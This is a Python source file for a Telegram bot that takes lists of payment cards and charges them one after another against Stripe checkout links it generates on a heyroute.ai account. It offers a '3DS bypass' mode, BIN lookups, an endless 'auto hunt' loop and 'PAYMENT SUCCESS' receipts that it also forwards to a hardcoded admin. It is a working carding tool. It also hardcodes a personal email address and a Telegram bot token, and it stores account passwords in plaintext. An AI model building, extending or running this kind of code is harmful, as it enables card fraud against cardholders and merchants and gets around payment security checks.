import asyncio
import json
import logging
import os
import re
import time
from html import escape
from pathlib import Path

from aiogram import Bot, Dispatcher, Router
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import Command, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import Message
from aiohttp import web

from heyroute_api import CREDIT_AMOUNT, CREDIT_RATE, HeyRouteClient, HeyRouteError
from hitter import (
    charge_card_with_3ds,
    charge_card_with_hitbot,
    get_bin_info,
    get_checkout_info_async,
    parse_card_autohitter,
)

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(name)s %(message)s")
log = logging.getLogger("heyroute-bot")

DATA_DIR = Path(os.environ.get("DATA_DIR") or Path(__file__).parent)
DATA_DIR.mkdir(parents=True, exist_ok=True)
ACCOUNTS_FILE = DATA_DIR / "accounts.json"
CARDS_FILE = DATA_DIR / "cards.json"

COOLDOWN_SECONDS = 10
ADMIN_DEFAULT_ID = 5010778910
ADMIN_DEFAULT_EMAIL = "fksk7850@gmail.com"

_last_hit_at = {}
_hit_mode = None
_bin_cache = {}
_active_hits = set()
_cancel_hits = set()
_auto_tasks = {}
_auto_enabled = set()
_awaiting_cards = {}
_pending_hits = {}

HIT_MODES = ("local", "hitbot")


def hit_mode() -> str:
    global _hit_mode
    if _hit_mode is None:
        mode = (os.environ.get("HITTER_MODE") or "local").strip().lower()
        _hit_mode = mode if mode in HIT_MODES else "local"
    return _hit_mode


def set_hit_mode(mode: str) -> None:
    global _hit_mode
    _hit_mode = mode


def mode_label(mode: str) -> str:
    return "Hitbot API (3DS2)" if mode == "hitbot" else "Local (3DS bypass)"


def admin_id() -> int:
    raw = (os.environ.get("ADMIN_ID") or "").strip()
    return int(raw) if raw.isdigit() else ADMIN_DEFAULT_ID


def admin_email() -> str:
    return (os.environ.get("ADMIN_EMAIL") or ADMIN_DEFAULT_EMAIL).strip()


def auto_delay() -> float:
    try:
        return max(1.0, float(os.environ.get("AUTO_DELAY") or "2"))
    except ValueError:
        return 2.0


def auto_enabled(uid: int) -> bool:
    return uid in _auto_enabled


def auto_running(uid: int) -> bool:
    task = _auto_tasks.get(uid)
    return bool(task and not task.done())


START_TEXT = (
    "<b>HeyRoute deposit bot</b>\n\n"
    f"Deposit <b>${CREDIT_AMOUNT // CREDIT_RATE}</b> and receive "
    f"<b>{CREDIT_AMOUNT} credits</b> ({CREDIT_RATE} credits per $1).\n\n"
    "Commands:\n"
    "/login - save or change account\n"
    "/cards - saved cards (tried first on every hit)\n"
    "/hit - generate a Stripe link and hit it\n"
    "/auto - toggle endless mode for /hit\n"
    "/stop - stop an endless run\n"
    "/mode - local 3DS bypass or Hitbot API\n"
    "/account - show saved account\n"
    "/logout - forget saved account\n"
    "/cancel - abort current input"
)


class DepositFlow(StatesGroup):
    email = State()
    password = State()


class HitFlow(StatesGroup):
    number = State()
    cards = State()


class CardFlow(StatesGroup):
    add = State()


router = Router()


def load_json_file(path: Path) -> dict:
    try:
        return json.loads(path.read_text(encoding="utf-8"))
    except (FileNotFoundError, ValueError):
        return {}


def save_json_file(path: Path, data: dict) -> None:
    tmp = path.with_suffix(".tmp")
    tmp.write_text(json.dumps(data, indent=2), encoding="utf-8")
    tmp.replace(path)


def load_accounts() -> dict:
    return load_json_file(ACCOUNTS_FILE)


def save_accounts(accounts: dict) -> None:
    save_json_file(ACCOUNTS_FILE, accounts)


def find_account_by_email(email: str) -> dict | None:
    target = (email or "").strip().lower()
    if not target:
        return None
    for entry in load_accounts().values():
        if (entry.get("email") or "").strip().lower() == target:
            return entry
    return None


def get_account(user_id: int) -> dict | None:
    account = load_accounts().get(str(user_id))
    if account:
        return account
    if user_id == admin_id():
        return find_account_by_email(admin_email())
    return None


def set_account(user_id: int, account: dict) -> None:
    accounts = load_accounts()
    accounts[str(user_id)] = account
    save_accounts(accounts)


def remove_account(user_id: int) -> None:
    accounts = load_accounts()
    if accounts.pop(str(user_id), None) is not None:
        save_accounts(accounts)


def load_saved_cards(uid: int) -> list:
    return list(load_json_file(CARDS_FILE).get(str(uid), []))


def save_saved_cards(uid: int, lines: list) -> None:
    data = load_json_file(CARDS_FILE)
    data[str(uid)] = lines
    save_json_file(CARDS_FILE, data)


def add_saved_cards(uid: int, lines: list) -> list:
    data = load_json_file(CARDS_FILE)
    existing = list(data.get(str(uid), []))
    for line in lines:
        if line not in existing:
            existing.append(line)
    data[str(uid)] = existing
    save_json_file(CARDS_FILE, data)
    return existing



def cookie_of(client: HeyRouteClient) -> str:
    return client.session.cookies.get("session") or ""


def mask(value: str) -> str:
    return "•" * max(4, min(len(value), 12))


def user_label(user) -> str:
    name = escape(user.full_name or str(user.id))
    if user.username:
        return f"{name} (@{escape(user.username)})"
    return name


def format_link(result: dict, number: str | None = None) -> str:
    link = escape(result["pay_link"], quote=False)
    hit = f"/hit {link}" if not number else f"/hit {link} {escape(number, quote=False)}"
    return (
        f"<b>Stripe checkout</b> — ${result['price_usd']:.2f} → "
        f"{result['credits']} credits\n\n"
        f"<code>{hit}</code>"
    )


def check_cooldown(user_id: int) -> int:
    remaining = COOLDOWN_SECONDS - (time.monotonic() - _last_hit_at.get(user_id, 0.0))
    return max(0, int(remaining) + 1) if remaining > 0 else 0


def card_line(card: dict) -> str:
    return f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}"


_FALLBACK_CARD_RE = re.compile(
    r"(\d[\d\s]{10,25}\d)[\D]+(\d{1,2})[\D]+(\d{2,4})[\D]+(\d{3,4})"
)


def parse_one_card(line: str) -> dict | None:
    card = parse_card_autohitter(line)
    if card:
        return card
    match = _FALLBACK_CARD_RE.search(line)
    if not match:
        return None
    number = re.sub(r"\s+", "", match.group(1))
    return parse_card_autohitter(
        f"{number}|{match.group(2)}|{match.group(3)}|{match.group(4)}"
    )


def parse_card_text(raw: str) -> tuple:
    cards, invalid = [], []
    for line in raw.splitlines():
        line = line.strip()
        if not line:
            continue
        card = parse_one_card(line)
        if card:
            cards.append(card)
        else:
            invalid.append(line)
    return cards, invalid


def cards_from_lines(lines: list) -> list:
    cards, _ = parse_card_text("\n".join(lines))
    return cards


def cards_prompt(replacing: bool = False) -> str:
    lead = (
        "Saved cards all failed. Send <b>new cards</b> for this link — "
        "they replace the saved list."
        if replacing
        else "Send the cards to hit — one per line, format <code>cc|mm|yy|cvv</code>."
    )
    return (
        f"{lead}\n\n"
        f"Mode: <b>{mode_label(hit_mode())}</b> — /mode to switch\n"
        "Cards you send are saved and used first on the next hits.\n"
        "/cancel to skip"
    )


def format_checkout(card: dict, result: dict, bin_info: dict | None,
                    checkout_data: dict, number: str | None) -> str:
    bin_brand = escape(str(bin_info.get("brand", "N/A"))) if bin_info else "N/A"
    bin_type = escape(str(bin_info.get("type", "N/A"))) if bin_info else "N/A"
    bin_level = escape(str(bin_info.get("level", "N/A"))) if bin_info else "N/A"
    bin_bank = escape(str(bin_info.get("bank", "N/A"))) if bin_info else "N/A"
    bin_country = escape(str(bin_info.get("country", "N/A"))) if bin_info else "N/A"
    bin_flag = bin_info.get("country_flag", "") if bin_info else ""

    price = checkout_data.get("price")
    price_str = f"{price:.2f}" if isinstance(price, (int, float)) else str(price or 0)
    amount = f"{checkout_data.get('currency') or 'USD'} {price_str}"
    merchant = escape(str(checkout_data.get("merchant") or "heyroute.ai"))
    email = escape(str(checkout_data.get("email") or "N/A"))
    link = escape(str(checkout_data.get("checkout_url") or "N/A"), quote=False)

    lines = [
        "━━━━━━━━━━━━━━━",
        "💠 <b>PAYMENT SUCCESS</b> 💠",
        "━━━━━━━━━━━━━━━",
        "",
        f"💳 <b>Card</b>: <code>{card_line(card)}</code>",
        "🔥 <b>Status</b>: Paid",
        f"💰 <b>Amount</b>: {escape(amount)}",
        f"🌐 <b>Site</b>: {merchant}",
        f"📩 <b>Mail</b>: {email}",
    ]
    if number:
        lines.append(f"🧾 <b>Number</b>: <code>{escape(str(number))}</code>")
    lines += [
        "",
        f"📦 <b>Info</b>: {bin_brand} - {bin_type} - {bin_level}",
        f"🏦 <b>Bank</b>: {bin_bank}",
        f"🌍 <b>Country</b>: {bin_country} {bin_flag}",
        "",
        f"🔗 {link}",
        "━━━━━━━━━━━━━━━",
    ]
    return "\n".join(lines)


def build_summary(total: int, charged: list, declined: list, invalid_count: int,
                  stopped: bool, elapsed: float) -> str:
    lines = []
    if stopped:
        lines.append("<b>Stopped early</b>")
    lines += [
        f"<b>Finished</b> — {total} card(s) in {elapsed:.1f}s",
        f"✅ Charged: <b>{len(charged)}</b> · ❌ Declined/errors: <b>{len(declined)}</b>",
    ]
    if invalid_count:
        lines.append(f"⚠️ Invalid lines skipped: <b>{invalid_count}</b>")
    if declined:
        lines.append("")
        for card, result in declined[:20]:
            reason = escape(str(result.get("response") or result.get("status") or "?"))
            lines.append(f"• <code>{card_line(card)}</code> — {reason}")
        if len(declined) > 20:
            lines.append(f"…and {len(declined) - 20} more")
    if charged:
        lines.append("")
        lines.append("<b>Charged:</b>")
        for card in charged[:30]:
            lines.append(f"• <code>{card_line(card)}</code>")
        if len(charged) > 30:
            lines.append(f"…and {len(charged) - 30} more")
    return "\n".join(lines)


async def bin_lookup(cc: str) -> dict | None:
    prefix = cc[:6]
    if prefix not in _bin_cache:
        _bin_cache[prefix] = await asyncio.to_thread(get_bin_info, cc)
    return _bin_cache[prefix]


def do_login(email: str, password: str) -> tuple:
    client = HeyRouteClient()
    user = client.login(email, password)
    return user, cookie_of(client)


def generate_for_account(account: dict) -> tuple:
    client = HeyRouteClient()
    client.user_id = account.get("heyroute_user_id")
    cookie = account.get("session_cookie")
    if cookie and client.user_id:
        client.session.cookies.set("session", cookie, domain="heyroute.ai")
        try:
            return client.create_deposit_link(CREDIT_AMOUNT), cookie_of(client), client.user_id
        except HeyRouteError:
            log.info("Saved session expired for %s, re-logging in", account["email"])
    client = HeyRouteClient()
    user = client.login(account["email"], account["password"])
    return client.create_deposit_link(CREDIT_AMOUNT), cookie_of(client), user.get("id")


async def notify_admin(bot: Bot, uid: int, label: str, receipt: str) -> None:
    target = admin_id()
    text = f"<b>HIT</b> · user <code>{uid}</code> · {label}\n\n{receipt}"
    try:
        await bot.send_message(target, text)
    except Exception:
        log.warning("Could not notify admin %s about hit from %s", target, uid)


def make_relink(uid: int, account: dict):
    async def relink() -> dict | None:
        try:
            result, cookie, heyroute_id = await asyncio.to_thread(generate_for_account, account)
        except Exception:
            log.exception("Could not generate a replacement link for %s", uid)
            return None
        account["session_cookie"] = cookie
        if heyroute_id:
            account["heyroute_user_id"] = heyroute_id
        set_account(uid, account)
        _last_hit_at[uid] = time.monotonic()
        return {
            "checkout_url": result["pay_link"],
            "price": result["price_usd"],
            "credits": result["credits"],
        }
    return relink


_SESSION_INACTIVE = (
    "no longer active",
    "session has expired",
    "session expired",
    "checkout session is no longer",
    "no such payment_page",
    "no challenge data and pi not succeeded",
)


def session_inactive(result: dict) -> bool:
    response = (result.get("response") or "").lower()
    return any(hint in response for hint in _SESSION_INACTIVE)


async def hit_batch(bot: Bot, chat_id: int, uid: int, label: str, pending: dict,
                    cards: list, mode: str, number: str | None = None,
                    invalid_count: int = 0, relink=None) -> dict:
    started = time.monotonic()
    status = await bot.send_message(
        chat_id, f"Preparing checkout — <b>{len(cards)}</b> card(s)..."
    )

    async def prepare(target: dict) -> tuple[dict, str, str]:
        data = {
            "checkout_url": target["checkout_url"],
            "price": target.get("price"),
            "credits": target.get("credits"),
            "currency": "USD",
            "merchant": "heyroute.ai",
        }
        note = ""
        try:
            info = await get_checkout_info_async(target["checkout_url"])
        except Exception:
            log.exception("Checkout init crashed for %s", target["checkout_url"])
            info = {"error": "init crashed"}
        if info and not info.get("error"):
            data.update({
                "pk": info.get("pk"),
                "cs": info.get("cs"),
                "init_data": info.get("init_data"),
                "merchant": info.get("merchant") or "heyroute.ai",
                "email": info.get("email"),
                "currency": (info.get("currency") or "USD").upper(),
            })
            if info.get("price"):
                data["price"] = info["price"]
            return data, mode, note
        if mode == "local":
            mode_fallback = "hitbot"
            note = " · init failed, using Hitbot API"
            return data, mode_fallback, note
        return data, mode, note

    checkout_data, mode, mode_note = await prepare(pending)

    charged, declined = [], []
    stopped = False
    last_edit = 0.0

    async def progress(text: str, force: bool = False) -> None:
        nonlocal last_edit
        now = time.monotonic()
        if not force and now - last_edit < 2.5:
            return
        last_edit = now
        try:
            await status.edit_text(text)
        except Exception:
            pass

    _active_hits.add(uid)
    _cancel_hits.discard(uid)
    relinks = 0
    expired = False
    try:
        await progress(
            f"Preparing checkout — <b>{len(cards)}</b> card(s) · {mode_label(mode)}{mode_note}",
            force=True,
        )
        for index, card in enumerate(cards, 1):
            if uid in _cancel_hits:
                stopped = True
                break
            result = None
            while True:
                await progress(
                    f"Hit <b>{index}/{len(cards)}</b> — <code>{card_line(card)}</code>...",
                    force=True,
                )
                try:
                    if mode == "hitbot":
                        result = await charge_card_with_hitbot(card, checkout_data)
                    else:
                        result = await charge_card_with_3ds(card, checkout_data)
                except Exception as exc:
                    log.exception("Charge crashed for %s", card_line(card))
                    result = {
                        "card": card_line(card),
                        "status": "ERROR",
                        "response": f"{type(exc).__name__}: {exc}"[:80],
                        "time": 0,
                    }
                if not session_inactive(result):
                    break
                if relink is None or relinks >= 3:
                    expired = True
                    break
                relinks += 1
                await progress(
                    f"Link expired — generating a fresh one "
                    f"(retry {relinks}/3, card {index}/{len(cards)})...",
                    force=True,
                )
                replacement = await relink()
                if not replacement:
                    expired = True
                    break
                pending = replacement
                checkout_data, mode, mode_note = await prepare(pending)
                await progress(
                    f"Fresh link ready · {mode_label(mode)}{mode_note} — continuing...",
                    force=True,
                )
            if expired:
                if result is not None:
                    declined.append((card, result))
                break

            bin_info = await bin_lookup(card["cc"])

            if result.get("status") == "CHARGED":
                charged.append(card)
                receipt = format_checkout(card, result, bin_info, checkout_data, number)
                try:
                    await bot.send_message(chat_id, receipt)
                except Exception:
                    log.exception("Failed to send receipt for %s", card_line(card))
                await notify_admin(bot, uid, label, receipt)
            else:
                declined.append((card, result))
    finally:
        _active_hits.discard(uid)
        _cancel_hits.discard(uid)

    elapsed = time.monotonic() - started
    summary = build_summary(len(cards), charged, declined, invalid_count, stopped, elapsed)
    if expired:
        summary += "\n\n⚠️ Link expired mid-batch — /hit for a fresh link."
    await progress(summary, force=True)
    return {
        "charged": charged, "declined": declined, "stopped": stopped,
        "mode": mode, "elapsed": elapsed, "expired": expired, "pending": pending,
    }


def start_auto_task(bot: Bot, chat_id: int, uid: int, number: str | None, label: str) -> None:
    _awaiting_cards.pop(uid, None)
    _pending_hits.pop(uid, None)
    task = asyncio.create_task(auto_hunt(bot, chat_id, uid, number, label))
    _auto_tasks[uid] = task

    def _cleanup(finished: asyncio.Task) -> None:
        if _auto_tasks.get(uid) is finished:
            _auto_tasks.pop(uid, None)

    task.add_done_callback(_cleanup)


async def auto_hunt(bot: Bot, chat_id: int, uid: int, number: str | None, label: str) -> None:
    cycle = 0
    failures = 0
    try:
        while True:
            cycle += 1
            account = get_account(uid)
            if not account:
                await bot.send_message(chat_id, "<b>Auto hunt stopped</b> — no saved account. /login first.")
                return

            head = f"<b>Auto hunt</b> · cycle {cycle}"
            try:
                status = await bot.send_message(chat_id, f"{head} — generating link...")
            except Exception:
                log.exception("Auto hunt could not post status")
                return

            try:
                result, cookie, heyroute_id = await asyncio.to_thread(generate_for_account, account)
            except HeyRouteError as exc:
                failures += 1
                try:
                    await status.edit_text(f"{head} — link failed\n<code>{escape(str(exc))[:200]}</code>")
                except Exception:
                    pass
                if failures >= 3:
                    await bot.send_message(chat_id, "<b>Auto hunt stopped</b> — 3 link failures in a row. Check /account or /login.")
                    return
                await asyncio.sleep(4)
                continue
            except Exception:
                log.exception("Auto link generation error for %s", uid)
                failures += 1
                if failures >= 3:
                    await bot.send_message(chat_id, "<b>Auto hunt stopped</b> — link generation keeps failing.")
                    return
                await asyncio.sleep(4)
                continue

            failures = 0
            account["session_cookie"] = cookie
            if heyroute_id:
                account["heyroute_user_id"] = heyroute_id
            set_account(uid, account)
            _last_hit_at[uid] = time.monotonic()

            pending = {
                "checkout_url": result["pay_link"],
                "price": result["price_usd"],
                "credits": result["credits"],
            }
            cards = cards_from_lines(load_saved_cards(uid))

            if not cards:
                _awaiting_cards[uid] = {"pending": pending, "number": number}
                await bot.send_message(
                    chat_id,
                    format_link(result, number) + "\n\n"
                    "<b>Auto hunt paused</b> — no saved cards.\n"
                    "Send cards for this link (one per line, they get saved) or /stop.",
                )
                return

            try:
                await status.edit_text(f"{head} — hitting <b>{len(cards)}</b> saved card(s)...")
            except Exception:
                pass

            outcome = await hit_batch(
                bot, chat_id, uid, label, pending, cards, hit_mode(), number,
                relink=make_relink(uid, account),
            )
            pending = outcome["pending"]

            if outcome["stopped"]:
                return

            if not outcome["charged"]:
                _awaiting_cards[uid] = {"pending": pending, "number": number}
                await bot.send_message(
                    chat_id,
                    format_link(result, number) + "\n\n"
                    "<b>Auto hunt paused</b> — saved cards all failed.\n"
                    "Send new cards for this link (they replace the saved list) or /stop.",
                )
                return

            try:
                await status.edit_text(
                    f"{head} — ✅ <b>{len(outcome['charged'])}</b> hit · next link..."
                )
            except Exception:
                pass
            await asyncio.sleep(auto_delay())
    except asyncio.CancelledError:
        return


async def ask_for_cards(message: Message, state: FSMContext, pending: dict, replacing: bool) -> None:
    uid = message.from_user.id
    _pending_hits[uid] = pending
    await state.set_state(HitFlow.cards)
    await state.update_data(pending=pending)
    await message.answer(cards_prompt(replacing))


@router.message(CommandStart())
async def cmd_start(message: Message, state: FSMContext) -> None:
    await state.clear()
    account = get_account(message.from_user.id)
    text = START_TEXT
    if account:
        text += f"\n\nSaved account: <b>{escape(account['email'])}</b> — /hit to start."
    else:
        text += "\n\nNo account saved yet. /login to start."
    await message.answer(text)


@router.message(Command("login"))
async def cmd_login(message: Message, state: FSMContext) -> None:
    await state.clear()
    await state.set_state(DepositFlow.email)
    await message.answer(
        "Send your <b>heyroute.ai email</b>.\n\n"
        "This will replace any saved account. /cancel to abort."
    )


@router.message(Command("cancel"))
async def cmd_cancel(message: Message, state: FSMContext) -> None:
    await state.clear()
    uid = message.from_user.id
    _awaiting_cards.pop(uid, None)
    _pending_hits.pop(uid, None)
    if uid in _active_hits:
        _cancel_hits.add(uid)
        await message.answer("Stopping after the current card...")
        return
    await message.answer("Cancelled.")


@router.message(Command("account"))
async def cmd_account(message: Message) -> None:
    uid = message.from_user.id
    account = get_account(uid)
    if not account:
        await message.answer("No account saved. /login to add one.")
        return
    await message.answer(
        "<b>Saved account</b>\n\n"
        f"Email: <code>{escape(account['email'])}</code>\n"
        f"Password: <code>{mask(account['password'])}</code>\n"
        f"HeyRoute user id: <code>{account.get('heyroute_user_id', '?')}</code>\n"
        f"Session: {'saved' if account.get('session_cookie') else 'none'}\n"
        f"Cards saved: <b>{len(load_saved_cards(uid))}</b>\n\n"
        "Use /login to change it, /logout to remove it."
    )


@router.message(Command("logout"))
async def cmd_logout(message: Message, state: FSMContext) -> None:
    await state.clear()
    remove_account(message.from_user.id)
    await message.answer("Saved account removed. /login to add another one.")


@router.message(Command("mode"))
async def cmd_mode(message: Message) -> None:
    parts = (message.text or "").split(maxsplit=1)
    if len(parts) == 2:
        arg = parts[1].strip().lower()
        if arg not in HIT_MODES:
            await message.answer("Usage: /mode local|hitbot")
            return
        set_hit_mode(arg)
        await message.answer(f"Hit mode set to <b>{mode_label(arg)}</b>.")
        return
    await message.answer(
        f"Current mode: <b>{mode_label(hit_mode())}</b>\n\n"
        "/mode local — 3DS bypass inside the bot\n"
        "/mode hitbot — external Hitbot API"
    )


@router.message(Command("cards"))
async def cmd_cards(message: Message, state: FSMContext) -> None:
    parts = (message.text or "").split(maxsplit=1)
    arg = parts[1].strip().lower() if len(parts) == 2 else ""
    uid = message.from_user.id
    if arg == "add":
        await state.set_state(CardFlow.add)
        await message.answer(
            "Send cards to save — one per line (<code>cc|mm|yy|cvv</code>).\n\n/cancel to abort."
        )
        return
    if arg == "clear":
        save_saved_cards(uid, [])
        await message.answer("Saved cards cleared.")
        return
    lines = load_saved_cards(uid)
    if not lines:
        await message.answer(
            "No saved cards. /cards add to save some.\n\nSaved cards are tried first on every hit."
        )
        return
    body = "\n".join(f"{i}. <code>{escape(line)}</code>" for i, line in enumerate(lines[:50], 1))
    more = f"\n…and {len(lines) - 50} more" if len(lines) > 50 else ""
    await message.answer(
        f"<b>Saved cards</b> ({len(lines)}):\n\n{body}{more}\n\n"
        "Tried first on every hit. /cards add · /cards clear"
    )


@router.message(CardFlow.add)
async def on_cards_add(message: Message, state: FSMContext) -> None:
    raw = (message.text or "").strip()
    cards, invalid = parse_card_text(raw)
    if not cards:
        await message.answer(
            "No valid cards found. Format <code>cc|mm|yy|cvv</code>, one per line. /cancel to abort."
        )
        return
    await state.clear()
    uid = message.from_user.id
    merged = add_saved_cards(uid, [card_line(card) for card in cards])
    text = f"Saved <b>{len(cards)}</b> card(s) — total <b>{len(merged)}</b>."
    if invalid:
        text += f"\n⚠️ Skipped <b>{len(invalid)}</b> invalid line(s)."
    await message.answer(text)



@router.message(Command("auto"))
async def cmd_auto(message: Message) -> None:
    parts = (message.text or "").split(maxsplit=1)
    uid = message.from_user.id
    if len(parts) == 2:
        arg = parts[1].strip().lower()
        if arg in ("on", "1", "yes"):
            _auto_enabled.add(uid)
            await message.answer(
                "<b>Auto mode on.</b>\n"
                "/hit now loops: generate link → hit saved cards → next link, until /stop."
            )
            return
        if arg in ("off", "0", "no"):
            _auto_enabled.discard(uid)
            await message.answer("<b>Auto mode off.</b> /hit is one link at a time again.")
            return
        await message.answer("Usage: /auto on|off")
        return
    await message.answer(
        f"Auto mode: <b>{'on' if auto_enabled(uid) else 'off'}</b>\n\n"
        "/auto on — /hit runs endlessly until /stop\n"
        "/auto off — /hit hits one link"
    )


@router.message(Command("stop"))
async def cmd_stop(message: Message, state: FSMContext) -> None:
    uid = message.from_user.id
    task = _auto_tasks.pop(uid, None)
    stopped_auto = bool(task and not task.done())
    if stopped_auto:
        task.cancel()
    _awaiting_cards.pop(uid, None)
    _pending_hits.pop(uid, None)
    await state.clear()
    if uid in _active_hits:
        _cancel_hits.add(uid)
    if stopped_auto:
        await message.answer("Auto hunt stopped.")
    elif uid in _active_hits:
        await message.answer("Stopping after the current card...")
    else:
        await message.answer("Nothing running.")


@router.message(Command("hit"))
async def cmd_hit(message: Message, state: FSMContext) -> None:
    parts = (message.text or "").split(maxsplit=1)
    number_arg = parts[1].strip() if len(parts) == 2 else None
    uid = message.from_user.id

    account = get_account(uid)
    if not account:
        await message.answer("No saved account. /login first.")
        return

    remaining = check_cooldown(uid)
    if remaining:
        await message.answer(f"Please wait {remaining}s before the next link.")
        return

    if auto_enabled(uid):
        if auto_running(uid):
            await message.answer("Auto hunt is already running. /stop to stop.")
            return
        await state.clear()
        start_auto_task(message.bot, message.chat.id, uid, number_arg, user_label(message.from_user))
        await message.answer(
            "<b>Auto hunt started</b> — fresh link every cycle, saved cards first,\n"
            "pauses to ask for new cards when they run out or all fail.\n\n/stop to stop."
        )
        return

    await state.set_state(HitFlow.number)
    await message.answer("Send the <b>number</b> for this hit.\n\n/cancel to abort.")


@router.message(HitFlow.number)
async def on_hit_number(message: Message, state: FSMContext) -> None:
    raw = (message.text or "").strip()
    if not raw:
        await message.answer("Send the number for this hit, or /cancel.")
        return
    number = raw
    await state.clear()

    uid = message.from_user.id
    account = get_account(uid)
    if not account:
        await message.answer("No saved account. /login first.")
        return

    remaining = check_cooldown(uid)
    if remaining:
        await message.answer(f"Please wait {remaining}s before the next link.")
        return

    status = await message.answer("Generating Stripe checkout...")
    try:
        result, cookie, heyroute_id = await asyncio.to_thread(generate_for_account, account)
    except HeyRouteError as exc:
        await status.edit_text(
            f"Failed:\n<code>{escape(str(exc))}</code>\n\n"
            "The saved login may be stale and the password no longer works. "
            "Use /login to update the account."
        )
        return
    except Exception:
        log.exception("Unexpected error for user %s", uid)
        await status.edit_text("Unexpected error contacting heyroute.ai. Try again later.")
        return

    account["session_cookie"] = cookie
    if heyroute_id:
        account["heyroute_user_id"] = heyroute_id
    set_account(uid, account)
    _last_hit_at[uid] = time.monotonic()

    pending = {
        "checkout_url": result["pay_link"],
        "price": result["price_usd"],
        "credits": result["credits"],
    }
    await status.edit_text(format_link(result, number))

    saved = cards_from_lines(load_saved_cards(uid))
    if saved:
        outcome = await hit_batch(
            message.bot, message.chat.id, uid, user_label(message.from_user),
            pending, saved, hit_mode(), number,
            relink=make_relink(uid, account),
        )
        pending = outcome["pending"]
        if outcome["stopped"] or outcome["charged"]:
            return
        await ask_for_cards(message, state, pending, replacing=True)
        return

    await ask_for_cards(message, state, pending, replacing=False)


@router.message(DepositFlow.email)
async def on_email(message: Message, state: FSMContext) -> None:
    email = (message.text or "").strip()
    if not email or "@" not in email:
        await message.answer("That does not look like an email. Send it again, or /cancel.")
        return
    await state.update_data(email=email)
    await state.set_state(DepositFlow.password)
    await message.answer(
        "Send your <b>password</b> as the next message.\n"
        "I will delete your message right after reading it.\n\n/cancel to abort."
    )


@router.message(DepositFlow.password)
async def on_password(message: Message, state: FSMContext) -> None:
    password = message.text or ""
    email = (await state.get_data()).get("email")
    await state.clear()

    try:
        await message.delete()
    except Exception:
        log.warning("Could not delete password message for user %s", message.from_user.id)

    if not password:
        await message.answer("No password received. /login to start again.")
        return

    uid = message.from_user.id
    status = await message.answer("Logging in to heyroute.ai...")

    try:
        user, cookie = await asyncio.to_thread(do_login, email, password)
    except HeyRouteError as exc:
        await status.edit_text(f"Login failed:\n<code>{escape(str(exc))}</code>\n\nUse /login to try again.")
        return
    except Exception:
        log.exception("Unexpected login error for user %s", uid)
        await status.edit_text("Unexpected error contacting heyroute.ai. Try again later.")
        return

    account = {
        "email": email,
        "password": password,
        "heyroute_user_id": user.get("id"),
        "session_cookie": cookie,
    }
    set_account(uid, account)
    await status.edit_text("Logged in. Generating Stripe checkout...")

    try:
        result, cookie, heyroute_id = await asyncio.to_thread(generate_for_account, account)
    except HeyRouteError as exc:
        await status.edit_text(
            f"Logged in, but link generation failed:\n<code>{escape(str(exc))}</code>\n\n"
            "Try /hit again in a moment."
        )
        return
    except Exception:
        log.exception("Unexpected link error for user %s", uid)
        await status.edit_text("Logged in, but generating the link failed. Try /hit again.")
        return

    account["session_cookie"] = cookie
    if heyroute_id:
        account["heyroute_user_id"] = heyroute_id
    set_account(uid, account)
    _last_hit_at[uid] = time.monotonic()

    pending = {
        "checkout_url": result["pay_link"],
        "price": result["price_usd"],
        "credits": result["credits"],
    }
    await status.edit_text(format_link(result))

    saved = cards_from_lines(load_saved_cards(uid))
    if saved:
        outcome = await hit_batch(
            message.bot, message.chat.id, uid, user_label(message.from_user),
            pending, saved, hit_mode(), None,
            relink=make_relink(uid, account),
        )
        pending = outcome["pending"]
        if outcome["stopped"] or outcome["charged"]:
            return
        await ask_for_cards(message, state, pending, replacing=True)
        return

    await ask_for_cards(message, state, pending, replacing=False)


@router.message(HitFlow.cards)
async def on_cards(message: Message, state: FSMContext) -> None:
    raw = (message.text or "").strip()
    uid = message.from_user.id
    data = await state.get_data()
    pending = data.get("pending") or _pending_hits.get(uid)

    if not pending:
        await state.clear()
        await message.answer("No Stripe link loaded. Use /hit to generate one.")
        return

    cards, invalid = parse_card_text(raw)
    if not cards:
        await message.answer(
            "No valid cards found. Use <code>cc|mm|yy|cvv</code>, one per line, or /cancel."
        )
        return

    await state.clear()

    save_saved_cards(uid, [card_line(card) for card in cards])
    account = get_account(uid)
    outcome = await hit_batch(
        message.bot, message.chat.id, uid, user_label(message.from_user),
        pending, cards, hit_mode(), pending.get("number"), len(invalid),
        relink=make_relink(uid, account) if account else None,
    )
    pending = outcome["pending"]

    if outcome["stopped"] or outcome["charged"]:
        _pending_hits.pop(uid, None)
        return

    _pending_hits[uid] = pending
    await state.set_state(HitFlow.cards)
    await state.update_data(pending=pending)
    await message.answer("All failed — send another batch (replaces saved cards), or /cancel.")


@router.message()
async def on_pending_cards(message: Message, state: FSMContext) -> None:
    uid = message.from_user.id
    entry = _awaiting_cards.get(uid)
    if not entry:
        return

    raw = (message.text or "").strip()
    cards, invalid = parse_card_text(raw)
    if not cards:
        await message.answer(
            "No valid cards found. Use <code>cc|mm|yy|cvv</code>, one per line, or /stop."
        )
        return

    _awaiting_cards.pop(uid, None)
    save_saved_cards(uid, [card_line(card) for card in cards])

    account = get_account(uid)
    outcome = await hit_batch(
        message.bot, message.chat.id, uid, user_label(message.from_user),
        entry["pending"], cards, hit_mode(), entry.get("number"), len(invalid),
        relink=make_relink(uid, account) if account else None,
    )
    entry["pending"] = outcome["pending"]

    if outcome["stopped"]:
        return

    if outcome["charged"]:
        if auto_enabled(uid) and not auto_running(uid):
            start_auto_task(message.bot, message.chat.id, uid, entry.get("number"),
                            user_label(message.from_user))
        return

    _awaiting_cards[uid] = entry
    await message.answer("All failed — send another batch (replaces saved cards), or /stop.")


def load_env_file(path: Path) -> None:
    if not path.is_file():
        return
    for line in path.read_text(encoding="utf-8").splitlines():
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        key, value = line.split("=", 1)
        os.environ.setdefault(key.strip(), value.strip())


async def main() -> None:
    load_env_file(Path(__file__).with_name(".env"))
    token = (os.environ.get("BOT_TOKEN") or "8931845627:AAGJtonBEQG1UZTIOLFmCE6A5OT7x61l0bo").strip()
    if not token:
        raise SystemExit("Set the BOT_TOKEN environment variable to your Telegram bot token.")

    bot = Bot(token, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    dp = Dispatcher()
    dp.include_router(router)

    async def health(_request: web.Request) -> web.Response:
        return web.json_response({"status": "ok"})

